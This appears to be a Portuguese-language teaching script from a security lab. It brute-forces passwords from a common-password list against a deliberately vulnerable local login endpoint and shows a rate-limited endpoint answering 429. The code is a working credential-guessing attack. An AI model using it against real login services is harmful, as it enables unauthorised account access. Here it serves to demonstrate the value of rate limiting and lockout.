#!/usr/bin/env python3
"""
brute_login.py - Brute-force de senha contra o /vuln/login da API do laboratório.

USO ÉTICO: só rode contra sistemas seus ou com autorização. Aqui, contra a API
de laboratório em http://localhost:8000.

Ideia: testar uma lista de senhas comuns para um usuário. Como a rota /vuln/login
NÃO tem rate limit nem bloqueio, o ataque tenta à vontade até acertar. Rode o
mesmo script contra /seguro/login e veja o servidor responder 429 (bloqueado) -
essa é a defesa (rate limit + lockout).

Exemplos:
    python brute_login.py joao                                      # /vuln: acha 123456
    python brute_login.py admin http://localhost:8000/seguro/login  # /seguro: bloqueia (429)
"""

import json
import sys
import urllib.error
import urllib.parse
import urllib.request

# "Top" senhas mais comuns - em um ataque real usa-se a rockyou.txt (milhões).
SENHAS = ["123456", "password", "12345678", "qwerty", "admin",
          "123456789", "senha", "abc123", "111111", "admin123", "suporte"]


def tentar(url: str, usuario: str, senha: str) -> bool:
    """Envia o login e retorna True se autenticou."""
    dados = urllib.parse.urlencode(
        {"usuario": usuario, "senha": senha}).encode()
    req = urllib.request.Request(url, data=dados, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            corpo = json.loads(resp.read() or b"{}")
            return bool(corpo.get("ok"))
    except urllib.error.HTTPError as e:
        if e.code == 429:
            print(
                "[!] 429 Too Many Requests - o servidor bloqueou (rate limit). Defesa funcionando!")
            sys.exit(0)
        return False  # 401 = senha errada


if __name__ == "__main__":
    usuario = sys.argv[1] if len(sys.argv) > 1 else "joao"
    url = sys.argv[2] if len(
        sys.argv) > 2 else "http://localhost:8000/vuln/login"

    print(f"[*] Alvo: {url}  usuário: {usuario}  ({len(SENHAS)} senhas)\n")
    for i, senha in enumerate(SENHAS, 1):
        print(f"    [{i}/{len(SENHAS)}] tentando '{senha}'...")
        if tentar(url, usuario, senha):
            print(f"\n[+] SENHA ENCONTRADA: {usuario} : {senha}")
            break
    else:
        print("\n[-] Nenhuma senha da lista funcionou.")
